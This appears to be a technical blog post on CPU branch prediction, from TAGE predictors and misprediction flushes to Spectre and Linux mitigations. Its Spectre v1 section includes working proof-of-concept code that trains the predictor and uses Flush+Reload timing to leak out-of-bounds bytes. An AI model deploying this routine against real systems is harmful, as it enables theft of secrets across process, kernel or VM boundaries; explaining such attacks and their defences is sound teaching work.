---
title: "Branch Prediction in Modern CPUs: Speculative Pipelines, 20-Cycle Flushes, and How Spectre Turned Speed Into a Leak"
description: "Modern CPUs execute 15 to 20 stages ahead of an unresolved if-statement. Here is how TAGE predictors hit 99% accuracy, what happens inside the Reorder Buffer when they miss, why branchless CMOV isn't always faster, and how Spectre weaponized transient execution."
pubDate: 2026-12-13
category: 'software-engineering'
tags: ['architecture', 'systems', 'hardware', 'performance', 'security', 'linux']
draft: false
readingTime: '18 min'
---

Sort an array of 32,768 random bytes once, and an unrelated loop summing `if (data[i] >= 128)` runs **four times faster**.

Same CPU. Same compiler flags. Identical instruction count, identical working set, identical L1 cache footprint. You changed nothing except the *order* of the numbers, and a loop burning 2.1 seconds drops below half a second.

Most engineers treat branch prediction as a minor micro-optimization. It isn't. Branch prediction is the load-bearing beam under every out-of-order CPU built since the mid-1990s and when hardware guesses wrong, it doesn't pause politely. It detonates 15 to 20 cycles of in-flight work.

Then in January 2018, Spectre proved the silicon never actually finishes cleaning up the blast radius.

*(Inspired by [The Coding Gopher's breakdown of Branch Prediction in Modern CPUs](https://thecodinggopher.substack.com/p/branch-prediction-in-modern-cpus), expanded here into the primary predictor papers, Reorder Buffer rollback mechanics, `CMOV` dependency chains, and Linux kernel Spectre mitigations.)*

---

## The Pipeline Tax: Why CPUs Cannot Wait for `if`

In typical compiled C or Rust binaries, **one in every five to seven x86 integer instructions** is a branch (`JZ`, `JNZ`, `JAE`, `CALL`, `RET`).

A five-stage textbook CPU could afford to stall one cycle after `CMP` + `JGE`. Modern desktop and server cores run **out-of-order (OoO) pipelines** stretching 14 to 20+ stages from instruction fetch to retirement:

1. **Fetch & Pre-decode**: Pull raw instruction bytes from L1I (or decoded µops from the µop cache).
2. **Decode**: Crack variable-length x86 instructions into fixed-width internal micro-operations (µops).
3. **Rename & Allocate**: Map architectural registers (`RAX`, `RDI`, `X0`) onto hundreds of hidden physical registers, claiming slots in the **Reorder Buffer (ROB)** and **Load/Store Queue (LSQ)**.
4. **Dispatch & Schedule**: Hold µops in reservation stations until operands arrive, then execute out of program order across ALUs and load pipes.
5. **Retire / Commit**: Commit ROB entries strictly *in program order* so architectural state stays exact.

Here is the trap. When the frontend fetches `if (data[i] >= 128)`, `data[i]` might sit in L2 cache (14 cycles) or DRAM (200+ cycles). Even from L1D, the comparison must crawl through rename, schedule, and ALU execution before resolving `fallthrough` versus `taken_target`.

Wait for every branch to resolve and a six-wide superscalar core collapses into a single-lane dirt road IPC drops well below `1.0`.

So the frontend refuses to wait. It predicts the branch *at fetch time*, renames downstream instructions past three or four unresolved `if` checks, and executes ahead speculatively. The exact cost of missing follows directly from CPI math:

$$
\text{CPI}_{\text{eff}} = \text{CPI}_{\text{base}} + f_{\text{branch}} \cdot p_{\text{miss}} \cdot P_{\text{flush}}
$$

Take concrete silicon numbers: $\text{CPI}_{\text{base}} = 0.50$ (2 retired instructions/cycle), $f_{\text{branch}} = 0.20$ (1 branch per 5 instructions), and $P_{\text{flush}} = 18$ cycles. At 95% accuracy ($p_{\text{miss}} = 0.05$), mispredictions add $0.20 \times 0.05 \times 18 = 0.18$ CPI a **36% slowdown** from missing one branch in twenty. Push accuracy to 99% ($p_{\text{miss}} = 0.01$) and overhead drops to $0.036$ CPI. That 4% accuracy gap is why architects dedicate huge SRAM budgets inside the **Branch Prediction Unit (BPU)** and why speculative windows also shape memory ordering hazards in [lock-free shared memory ring buffers](/posts/lock-free-shared-memory-ring-buffer-c11-atomics).

---

## How Hardware Predicts the Future: From 2-Bit Counters to TAGE

Predicting a branch at fetch time means answering two questions *before decoding completes*: **where** it jumps, and **whether** it jumps.

Target addresses come from the **Branch Target Buffer (BTB)**, a PC-indexed cache of previously taken branch targets. Function returns (`RET`) bypass the BTB because helpers like `memcpy` return to thousands of call sites; instead, cores push `PC + insn_len` onto a circular **Return Address Stack (RAS)** (typically 16–48 entries) on `CALL` and pop it on `RET`.

Direction prediction taken vs. not taken took forty years of architecture research to push past 99%.

### Smith's 2-Bit Saturating Counter (1981)
In ISCA 1981, James E. Smith showed why a 1-bit last-outcome flag mispredicts **twice** on every loop: once on loop exit, and again on the *first iteration of the next loop call* because that exit flipped the bit to `0`.

Smith replaced it with a **2-bit saturating counter** (`00` Strongly NT, `01` Weakly NT, `10` Weakly Taken, `11` Strongly Taken). Exiting a hot loop only drops `11` to `10` (still Weakly Taken). Two consecutive misses are required to flip prediction direction, absorbing loop boundaries cleanly.

### Two-Level Adaptive Predictors & `gshare` (1991–1993)
Standalone 2-bit counters still miss alternating patterns (`T, NT, T, NT`) and correlated branches:

```c
if (a == 2) a = 0;   // Branch B1
if (a == 0) b += 1;  // Branch B2 depends on B1
```

Tse-Yu Yeh and Yale Patt (1991/1992) split history from counters: a **Branch History Register (BHR)** shifts in the last $h$ true/false outcomes, indexing a **Pattern History Table (PHT)** of 2-bit counters (`GAg`/`GAp`/`PAg`/`PAp`). Scott McFarling (1993) refined this into **`gshare`** XORing PC bits with the Global History Register (`PC ^ GHR`) to cut aliasing paired with **tournament predictors** that select between local and global predictions per PC.

### Perceptrons (2001)
Raw history tables explode exponentially: 30 bits of history needs $2^{30}$ entries. Daniel Jiménez and Calvin Lin (HPCA 2001) replaced lookup tables with a **perceptron** computing a dot product of integer weights $w_i$ against bipolar history bits $x_i \in \{-1, +1\}$:

$$
y = w_0 + \sum_{i=1}^{h} x_i w_i
$$

Predict Taken if $y \ge 0$, Not Taken if $y < 0$. No hardware multiplier needed, just add/subtract trees, and area scales **linearly** $O(h)$ a technique early AMD Zen cores adopted directly.

### TAGE & ITTAGE: The Modern Reigning Champion (2006–Present)
André Seznec and Pierre Michaud's **TAGE (TAgged GEometric history length)** (JILP 2006) remains the backbone of modern Intel, AMD, and Apple predictors.

Short loops need 4 branches of history; deep parsers need 400. TAGE runs one tagless base bimodal table $T_0$ alongside multiple tagged tables $T_1 \dots T_k$, indexed by **geometrically increasing** global history lengths:

$$
L(i) = \left\lfloor \alpha^{i-1} \cdot L(1) + 0.5 \right\rfloor
$$

All tables probe in parallel from $L(1) \approx 4$ bits up to $L(k) \approx 500+$ bits:

```mermaid
graph TB
    PC["Program Counter (PC)"]
    GHR["Global History Register<br/>(500+ branch bits)"]

    T0["Base Bimodal T0<br/>(Tagless fallback)"]
    T1["Tagged T1<br/>L(1) = 4 bits"]
    T2["Tagged T2<br/>L(2) = 12 bits"]
    TK["Tagged Tk<br/>L(k) = 500+ bits"]

    Match["Longest Matching Tag<br/>(Provider vs. altpred)"]
    BTB["BTB / RAS / ITTAGE<br/>(Target Address)"]
    Final["Steer Instruction Fetch"]

    PC --> T0
    PC --> T1
    PC --> T2
    PC --> TK
    GHR --> T1
    GHR --> T2
    GHR --> TK

    T0 --> Match
    T1 --> Match
    T2 --> Match
    TK --> Match

    PC --> BTB
    GHR --> BTB
    Match --> Final
    BTB --> Final
```

The longest matching tag provides the prediction (`provider`), falling back to the second-longest match (`altpred`) while a newly allocated entry has weak boundary confidence. Two-bit usefulness counters (`u`) protect hot long-history entries from thrashing. For indirect jumps (`call *%rax` in C++ vtables), **ITTAGE** applies the exact same geometric history indexing to predict target addresses, while modern cores pair TAGE with small statistical correctors and AMD Zen 5 adds a **2-ahead TAGE** predicting two taken branches per cycle.

| Predictor Generation | Core Mechanism | History Scaling | Primary Weakness | Silicon Adoption |
| :--- | :--- | :--- | :--- | :--- |
| **Smith 2-Bit (1981)** | Saturating counter (`00`..`11`) | None (per-PC only) | Blind to alternating or correlated branches | Early RISC, embedded cores, TAGE base $T_0$ |
| **Yeh & Patt / `gshare` (1991–1993)** | BHR + PHT (`PC ^ GHR`) | Exponential $O(2^h)$ | Aliasing past ~14–16 history bits | Pentium Pro through Core 2 |
| **Perceptron (2001)** | Linear weight dot product | Linear $O(h)$ | Misses non-linearly separable XOR patterns | Early AMD Zen, hybrid correctors |
| **TAGE / ITTAGE (2006+)** | Geometric tagged tables + `altpred` | Multi-scale (4 to 500+ bits) | SRAM area & cold allocation warmup | Intel Core/Xeon, AMD Zen 2–5, Apple M-series |

---

## The 15–20 Cycle Hangover: Inside a Misprediction Flush

When the 1% miss hits, the pipeline pays for all that optimism at once.

Suppose the BPU predicts `Taken` on `if (data[i] >= 128)`. For fifteen cycles, the frontend fetches wrong-path instructions, renames registers onto physical registers, and packs dozens of µops into the ROB. Then the `CMP` + `JCC` µop executes out of order and discovers the truth: **Not Taken**.

```mermaid
graph TB
    subgraph Recovery["2. Misprediction Recovery"]
        direction TB
        EU["Branch EU Flags<br/>Direction/Target Mismatch"] --> Squash["Squash Younger Entries<br/>(ROB, Scheduler & LSQ)"]
        Squash --> RAT["Rollback RAT Checkpoint<br/>& Reclaim Physical Regs"]
        RAT --> Steer["Re-Steer PC & Refill<br/>(14-20+ Cycle Bubble)"]
    end

    subgraph Spec["1. Speculative Window"]
        direction TB
        Fetch["Frontend Fetches<br/>Predicted Path"] --> Rename["RAT Maps Arch Regs<br/>to Physical Regs (PRF)"]
        Rename --> ROB["ROB & LSQ Fill with<br/>50-150 Younger Micro-ops"]
    end
```

Mismatch triggers an immediate pipeline squash for every µop younger than the branch:

1. **ROB, Scheduler, and LSQ Squash**: Younger µops in reservation stations, load queues, and speculative store buffers are nuked before touching architectural registers or cache.
2. **RAT Recovery**: The speculative **Register Alias Table (RAT)** rolls back to a branch-boundary checkpoint (or walks the ROB in reverse) to reclaim wasted physical registers.
3. **Frontend Re-Steer**: The fetcher flushes wrong-path buffers, points the PC at the true target, and waits 14–20+ cycles for fresh µops to refill Fetch, Decode, Rename, and Schedule.

Notice that recovery latency isn't a single constant per chip: hitting the decoded **Op-Cache** (µop cache) bypasses x86 variable-length decode and recovers faster than missing out to legacy fetch/decode.

| Microarchitecture | ROB Capacity (Approx.) | Typical Op-Cache Mispredict Penalty | Legacy Fetch / Cold Decode Penalty | Notable BPU Notes |
| :--- | :--- | :--- | :--- | :--- |
| **Intel Golden Cove** (Alder Lake / Sapphire Rapids) | ~512 entries | ~17 cycles | ~20+ cycles | Deep 6-wide µop cache; large OoO window |
| **Intel Lion Cove** (Lunar Lake / Arrow Lake P-core) | ~576 entries | ~15–18 cycles | ~20+ cycles | Expanded decoupled frontend prediction |
| **AMD Zen 4** (Ryzen 7000 / EPYC Genoa) | ~320 entries | ~11–13 cycles | ~18+ cycles | Fast Op-Cache recovery keeps loops cheap |
| **AMD Zen 5** (Ryzen 9000 / EPYC Turin) | ~448 entries | Low-to-mid teens | ~20+ cycles | Dual-ahead 2-taken-branches/cycle TAGE |
| **Apple Silicon P-cores** (Firestorm M1 – M4) | ~330 coalesced retire entries (~623 renames on M1)* | ~13–14 cycles (M1); ~11–16 cycles (M1–M4 range)* | Slightly higher on L1I miss | Fixed 32-bit ARM64 decode skips x86 µop cache |

*\*Apple publishes no official ROB depths or penalties; Firestorm M1 figures come from [Dougall Johnson's microarchitectural measurements](https://dougallj.github.io/applecpu/firestorm.html), where ~330 coalesced ROB entries track ~623 in-flight renamed instructions.*

### Watching 655 Million Flushes Live with `perf stat`

Compile this 30-line threshold loop over 32,768 bytes (`40,000` outer iterations = `1.31` billion checks) and toggle sorting via CLI argument:

```c
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>

#define ARRAY_SIZE 32768
#define ITERATIONS 40000

static int cmp_u8(const void *a, const void *b) {
    return (*(const uint8_t *)a) - (*(const uint8_t *)b);
}

int main(int argc, char **argv) {
    uint8_t *data = malloc(ARRAY_SIZE);
    srand(42);
    for (size_t i = 0; i < ARRAY_SIZE; i++) {
        data[i] = (uint8_t)(rand() & 0xFF);
    }

    if (argc > 1 && argv[1][0] == '1') {
        qsort(data, ARRAY_SIZE, sizeof(uint8_t), cmp_u8);
    }

    uint64_t sum = 0;
    for (int it = 0; it < ITERATIONS; it++) {
        for (size_t i = 0; i < ARRAY_SIZE; i++) {
            if (data[i] >= 128) {
                sum += data[i];
            }
        }
    }

    printf("sum=%llu\n", (unsigned long long)sum);
    free(data);
    return 0;
}
```

Disable compiler vectorization and if-conversion so GCC emits a real scalar conditional branch instead of SIMD `vpcmpgtb` or `cmov` (newer GCC versions with GIMPLE `phiopt` may also require `-fno-tree-cselim` or `-mbranch-cost=0`), then watch `perf stat`:

```bash
$ gcc -O2 -fno-tree-vectorize -fno-if-conversion -fno-if-conversion2 branch_bench.c -o branch_bench

$ perf stat -e cycles,instructions,branches,branch-misses ./branch_bench 0
 Performance counter stats for './branch_bench 0':
     9,428,114,502      cycles
     6,555,532,190      instructions              #    0.70  insn per cycle
     2,621,694,410      branches
       655,104,881      branch-misses             #   24.99% of all branches
       2.194218403 seconds time elapsed

$ perf stat -e cycles,instructions,branches,branch-misses ./branch_bench 1
 Performance counter stats for './branch_bench 1':
     1,841,920,104      cycles
     6,561,140,820      instructions              #    3.56  insn per cycle
     2,622,318,450      branches
            68,412      branch-misses             #    0.003% of all branches
       0.431084912 seconds time elapsed
```

Sorting `32,768` bytes once before the 40,000-pass loop adds ~5.6M instructions and ~620K branches at startup less than 0.1% of the loop's ~6.56B instructions and ~2.62B branches (two branches per inner element: `if (data[i] >= 128)` plus the `for` loop back-edge). On unsorted uniform random bytes, the loop back-edge predicts ~100% while the `if` branch misses 50% of the time, putting total `branch-misses` at **24.99%**, dragging IPC down to **0.70**, and burning **2.19s**. Sort once and misses collapse to **0.003%** IPC jumps **5x** to **3.56** and wall time drops to **0.43s**.

C++ virtual methods and Rust `dyn Trait` dispatch obey the same law. Iterate over 50,000 shuffled `Entity*` pointers calling `entity->update()` and ITTAGE constantly flushes on unpredictable targets; sort or bucket objects by concrete type and `call *%rax` predicts near 100%.

---

## The Branchless Trap: Why `CMOV` Can Lose to `JCC`

After seeing 655 million branch misses, the knee-jerk reaction is simple: *"Ban `if` in hot loops! Replace every branch with `CMOV`!"*

That advice routinely makes real code **2x slower**.

A conditional jump (`JCC`) creates a **control dependency** which TAGE breaks completely whenever the branch is predictable. Iteration `k + 1` speculates freely without waiting for iteration `k` to finish comparing.

A conditional move (`CMOV`) eliminates flushes by executing both paths and picking one creating a **three-input data dependency** (`EFLAGS` + candidate source + previous destination register). When iteration `k + 1` consumes `sum` from iteration `k`, `CMOV` serializes the entire loop onto one slow dependency chain:

```asm
; Branchy: speculation breaks the loop dependency when predictable
    cmp     $128, %edx
    jb      .skip             ; Unsigned < 128 (exact complement of cmovae)
    add     %rdx, %rax        ; Independent across iterations on correct prediction
.skip:

; Branchless: forces a 3-input serial dependency chain on %rax
    lea     (%rax,%rdx), %rcx ; Speculatively compute sum + data[i]
    cmp     $128, %edx        ; Set flags
    cmovae  %rcx, %rax        ; Waits for %rax (prev iter), %rcx, AND flags
```

Linus Torvalds (in his 2007 GCC `cmov` rant) and Agner Fog's microarchitecture tables both hammer this exact rule: a serial `CMOV` dependency costs ~1–2 cycles on *every* iteration, guaranteed. A predictable `JCC` costs ~0 cycles inside the OoO window and only pays 18 cycles on a rare miss. Break-even sits around:

$$
p_{\text{miss}} < \frac{2\text{ cycles}}{18\text{ cycles}} \approx 11\%
$$

If your branch predicts better than ~89%, keep the branch (assisted by `[[likely]]`, `__builtin_expect`, or PGO). Save `CMOV` and pure [bit-hacking branchless masks](/posts/the-systems-engineers-guide-to-bit-hacking-and-bit-banging) for two cases: irreducibly random 50/50 branches (`binary_search`, quicksort partitions on random keys) and constant-time crypto. ARM64's `CSEL` avoids x86 flag-clobbering quirks, though the same serial data-dependency math holds across [x86-64 and aarch64](/posts/when-to-choose-x86-64-vs-aarch64).

---

## When Speculation Turns Traitors: Spectre v1 and Spectre v2

For twenty-five years, hardware architects trusted one clean boundary: **speculative side effects don't matter as long as architectural state rolls back.**

If a branch mispredicted, the ROB wiped transient registers and canceled pending stores. Which 64-byte lines got pulled into L1D, L2, or L3 cache during those transient 15 cycles? Considered harmless noise.

In January 2018, Paul Kocher et al. published **Spectre** (IEEE S&P 2019), turning that noise into a universal read primitive. **ROB rollback cleans registers, not cache lines.**

### Spectre Variant 1: Bounds Check Bypass (`CVE-2017-5753`)

Take a standard bounds-checked lookup inside a kernel syscall or VM sandbox:

```c
size_t array1_size = 16;
uint8_t array1[16] = { 1, 2, 3, /* ... */ };
uint8_t array2[256 * 4096]; // Probe buffer: 256 pages (4096-byte stride)
volatile uint8_t temp = 0;  // Sink prevents -O2 dead-code elimination

void victim_function(size_t x) {
    if (x < array1_size) {
        // Speculatively loads secret & touches cache BEFORE bounds resolves
        temp &= array2[array1[x] * 4096];
    }
}
```

Two details make real silicon leak cleanly: the **`4096`-byte stride** keeps each guess on a separate 4 KiB page so hardware next-line prefetchers don't smear adjacent lines, and the **`volatile` sink** stops `-O2` from deleting the probe read.

Now watch `Flush+Reload` extract an out-of-bounds byte:

```c
#include <string.h>
#include <x86intrin.h>

uint8_t leak_byte(size_t malicious_x) {
    int scores[256] = {0};

    // Pre-dirty array2 so Linux maps distinct physical pages instead of
    // sharing the single read-only ZERO_PAGE (which aliases PIPT L2/L3 cache lines)
    memset(array2, 1, sizeof(array2));

    for (int trial = 0; trial < 50; trial++) {
        // 1. Flush all 256 probe pages out of CPU caches
        for (int i = 0; i < 256; i++) {
            _mm_clflush(&array2[i * 4096]);
        }
        _mm_mfence();

        // 2. Train TAGE (5 valid calls, 1 malicious) while stalling array1_size
        size_t training_x = trial % array1_size;
        for (int j = 29; j >= 0; j--) {
            _mm_clflush(&array1_size); // Force bounds check to stall on DRAM
            _mm_mfence();

            // Branchless selector: 0xFFFF... when (j % 6 == 0), 0 otherwise
            size_t mask = -(size_t)((j % 6) == 0);
            size_t x = training_x ^ ((training_x ^ malicious_x) & mask);

            victim_function(x);
        }

        // 3. Reload & time in shuffled order to beat stride prefetcher
        unsigned int junk = 0;
        for (int i = 0; i < 256; i++) {
            int mix_i = ((i * 167) + 13) & 255;
            volatile uint8_t *addr = &array2[mix_i * 4096];

            _mm_lfence();
            uint64_t t1 = __rdtscp(&junk);
            _mm_lfence(); // Prevent OoO load of *addr hoisting ahead of t1
            junk = *addr;
            _mm_lfence();
            uint64_t dt = __rdtscp(&junk) - t1;

            if (dt <= 80 && mix_i != array1[training_x]) {
                scores[mix_i]++; // Fast L1/L3 hit vs ~200+ cycle DRAM miss
            }
        }
    }
    int best = 0;
    for (int i = 1; i < 256; i++) {
        if (scores[i] > scores[best]) best = i;
    }
    return (uint8_t)best;
}
```

```mermaid
sequenceDiagram
    participant Att as Attacker
    participant BPU as BPU & Cache
    participant ROB as Speculative ROB

    Note over Att,ROB: Phase 1  Train TAGE Predictor
    Att->>BPU: victim_function(valid_x) x5
    BPU-->>BPU: Counter -> Strongly Taken

    Note over Att,ROB: Phase 2  Flush & Transient Leak
    Att->>BPU: clflush(array2[*]) &<br/>clflush(array1_size)
    Att->>ROB: victim_function(malicious_x)
    BPU-->>ROB: Predicts Taken while<br/>array1_size stalls from DRAM
    ROB->>BPU: Transient read<br/>s = array1[malicious_x]
    ROB->>BPU: Transient load<br/>array2[s * 4096] fills L1/L3
    Note over ROB: array1_size arrives:<br/>Misprediction!
    ROB-->>ROB: Squash ROB & RAT<br/>(cache line stays dirty)

    Note over Att,ROB: Phase 3  Covert Channel Recovery
    Att->>BPU: rdtscp probe<br/>array2[mix_i * 4096]
    BPU-->>Att: Cache hit (<80 cycles)<br/>reveals secret byte s
```

Flushing `array1_size` (serialized by `_mm_mfence()`) forces the bounds check to wait ~200 DRAM cycles plenty of time for the OoO core to speculatively read `array1[malicious_x]` and touch `array2[s * 4096]` before ROB squash. Shuffled `__rdtscp()` probes bracketed by `_mm_lfence()` spot the single warm cache line immediately.

### Spectre Variant 2 (`CVE-2017-5715`) and Branch History Injection

Spectre v2 generalized the attack to indirect jumps (`call *%rax`) via the shared BTB and ITTAGE predictor. Before 2018, unprivileged code running at colliding low virtual-address bits could train the BTB so a subsequent kernel indirect call speculatively jumped to an attacker-chosen disclosure gadget inside kernel `.text`.

Intel **eIBRS** (Ice Lake+) and AMD **AutoIBRS** (Zen 4+) tagged BTB entries by privilege domain. Yet the **Branch History Buffer (BHB)** remained shared across rings. In 2022, VUSec's **Branch History Injection (BHI)** showed user-space code executing crafted direct branches right before a syscall could bias kernel history state steering a kernel indirect branch onto *another legitimate kernel target already in the kernel's own BTB*.

---

## The Mitigation Tax: How Linux Pays for Silicon Ghosts

OS and compiler engineers couldn't wait years for clean silicon, so Linux layered software traps on top of hardware fixes each with a measurable bill.

### 1. `array_index_nospec()`: Data-Flow Clamping (`<1%` overhead)
Sprinkling `LFENCE` barriers after every kernel bounds check wrecks OoO throughput. Instead, Linux's `array_index_nospec(index, size)` (`arch/x86/include/asm/barrier.h`) clamps speculative out-of-bounds indices using pure arithmetic flags:

```c
/* Simplified from arch/x86/include/asm/barrier.h */
static inline unsigned long array_index_mask_nospec(unsigned long index,
                                                    unsigned long size)
{
    unsigned long mask;

    asm volatile ("cmp %1,%2; sbb %0,%0;"
                  : "=r" (mask)
                  : "g"(size), "r" (index)
                  : "cc");
    return mask;
}
```

`cmp` sets `CF = 1` iff `index < size`; `sbb` (`0 - 0 - CF`) computes `~0UL` in bounds and `0` out of bounds. Multiplying/masking `index & mask` clamps rogue speculative indices to `0` at <1% runtime cost.

### 2. Retpoline & RSB Stuffing (`5%–30%+` on indirect-heavy paths)
On pre-eIBRS silicon, Google's **Retpoline** rewrote `jmp *%rax` into a synthetic `call`/`ret` loop trapped on the Return Address Stack:

```asm
    call    set_up_target
capture_spec:
    pause                   ; Throttle speculative loop
    lfence                  ; Halt further transient issue
    jmp     capture_spec    ; Trap speculation until real ret resolves
set_up_target:
    mov     %rax, (%rsp)    ; Overwrite stack return slot, NOT hardware RAS
    ret                     ; Speculates into capture_spec via RAS
```

Because `mov %rax, (%rsp)` updates memory without touching the hardware RAS, speculation traps harmlessly inside `capture_spec` until `%rax` resolves. Two catches: Retpoline hits syscall/eBPF/VM-heavy workloads for **5% to 30%+**, and on Skylake+ / Zen 1–2 CPUs, deep call stacks **underflow the 16-entry RSB and fall back to the BTB** (later exploited by **Retbleed**) forcing Linux to run `FILL_RETURN_BUFFER` (RSB stuffing) on every context switch and VM exit.

### 3. Hardware Tagging & BHI Scrubbing (`spectre_bhi=on`)
Modern **eIBRS** and **AutoIBRS** silicon restored near-zero base Spectre v2 overhead. Still, multi-tenant hosts sharing a kernel across containers or high-frequency syscalls the exact isolation boundary we weighed in [VMs, containers, and microVMs](/posts/vms-vs-containers-vs-microvms) must scrub shared BHB history via **`spectre_bhi=on`** (software clearing loops or Intel `BHI_DIS_S` on kernel/VM entry), paying another **1% to 5%** tax on syscall-dense paths.

| Threat / CVE | Attack Surface | Linux / Compiler Defense | Hardware Defense | Typical Runtime Overhead |
| :--- | :--- | :--- | :--- | :--- |
| **Spectre v1** (`CVE-2017-5753`) | Bounds-check bypass via transient cache fill | `array_index_nospec()` (`cmp`/`sbb` mask) | `LFENCE`, ARM `CSDB` | **< 1%** (targeted masking) |
| **Spectre v2** (`CVE-2017-5715`) | Indirect `call`/`jmp` BTB poisoning | **Retpoline** + **RSB stuffing** (`FILL_RETURN_BUFFER`) | **eIBRS** (Ice Lake+) / **AutoIBRS** (Zen 4) | **5%–30%+** (Retpoline); **~0%–2%** (eIBRS/AutoIBRS) |
| **Spectre-BHB / BHI** (`CVE-2022-0001`) | User-space BHB steering kernel indirect calls | `spectre_bhi=on` BHB-clearing loop | Intel `BHI_DIS_S` MSR | **1%–5%** on syscall-heavy workloads |
| **Retbleed** (`CVE-2022-29900 / 29901`) | RSB underflow falling back to BTB | `JMP2RET` / SRSO return-thunk + IBPB | Modern RSB/RAP isolation | **5%–20%+** on Skylake / Zen 1–3 |

---

Modern CPUs bought their speed by gambling twenty clock cycles ahead of the math. TAGE predictors make that bet pay off 99 times out of 100 right until an unsorted array burns 18 cycles on every coin flip, or a single speculative cache line remembers a secret the Reorder Buffer swore it erased.
